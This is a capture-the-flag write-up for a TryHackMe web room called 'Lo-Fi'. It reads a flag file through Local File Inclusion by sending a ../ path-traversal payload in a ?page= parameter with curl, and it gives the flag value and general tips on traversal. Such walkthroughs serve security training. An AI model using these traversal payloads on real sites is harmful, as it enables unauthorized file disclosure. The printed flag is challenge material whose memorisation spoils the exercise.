# Lo-Fi — TryHackMe Writeup

**Challenge:** Lo-Fi  
**Category:** Web  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** [tryhackme.com/room/lofi](https://tryhackme.com/room/lofi)  
**Target OS:** Linux  
**Solver:** zham

**Flags:**
- Flag: `flag{e4478e0eab69bd642b8238765dcb7d18}`

---

## Description

"Want to hear some lo-fi beats, to relax or study to? We've got you covered!"

A web challenge focused on **LFI (Local File Inclusion)**. The app has a music player with a `?page=` parameter that loads PHP files. The goal is to abuse the parameter to traverse the filesystem and read the flag from the root of the filesystem.

---

## Prerequisites

- TryHackMe AttackBox (or Kali Linux with stable VPN)
- Tools: `curl`

---

## Step 1: Start the Machine and AttackBox

Click **Start Machine** inside Task 1 on TryHackMe. Also click **Start AttackBox** at the top right. Wait for both to fully start.

The challenge says to navigate to `http://10.48.149.11` using the AttackBox.

---

## Step 2: Explore the Web App

The site is a Lo-Fi music player. The navigation links reveal the vulnerable parameter:

```
/?page=relax.php
/?page=sleep.php
/?page=chill.php
```

The `page` parameter loads PHP files directly — a classic LFI entry point.

---

## Step 3: Exploit LFI — Path Traversal

The challenge says the flag is in the **root of the filesystem**. Use `../` to traverse up from the web root and read `/flag.txt`:

```bash
curl "http://10.48.149.11/?page=../../../../../flag.txt"
```

**Result:**
```
flag{e4478e0eab69bd642b8238765dcb7d18}
```

✅ **Flag: `flag{e4478e0eab69bd642b8238765dcb7d18}`**

**Why this works:** The app takes the `page` parameter and includes it directly as a file. By using `../` sequences we climb up the directory tree from the web root (`/var/www/html`) all the way to `/`, then read `flag.txt`.

---

## Mistakes Made

### ❌ Tried `?page=../../../../etc/flag`
The file doesn't exist at `/etc/flag`. The challenge says the flag is in the **root of the filesystem** (`/`), not in `/etc`.

### ❌ Tried `?page=../../../../flag` (without `.txt`)
The app returned "does not exist" — the file needs the `.txt` extension: `flag.txt`.

### ❌ Tried running curl from Kali instead of AttackBox
The VPN kept dropping on Kali, causing `curl: (28) Failed to connect`. The AttackBox is already inside TryHackMe's network so it connects directly without needing a VPN. Use AttackBox as a fallback when VPN is unstable.

---

## All Flags Summary

| Flag | Location | Value |
|------|----------|-------|
| Flag | `/flag.txt` (root of filesystem via LFI) | `flag{e4478e0eab69bd642b8238765dcb7d18}` |

---

## Attack Chain Summary

```
Web app has /?page= parameter loading PHP files
   ↓
Path traversal: ../../../../../flag.txt
   ↓
App includes /flag.txt → flag returned in response
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `curl` | Send HTTP request with LFI payload |
| TryHackMe AttackBox | Direct network access to target without VPN |

---

## Key Takeaways

1. **`?page=` parameters are LFI candidates** — if the app loads files by name, try path traversal
2. **The flag location matters** — "root of the filesystem" means `/flag.txt`, not `/etc/flag`
3. **Try common extensions** — if a path doesn't work, try adding `.txt`, `.php`, `.html`
4. **Use AttackBox when VPN is unstable** — it's already inside TryHackMe's network and doesn't need a VPN connection
5. **More `../` never hurts** — going too far up just lands at `/` again, so use 5-6 levels to be safe
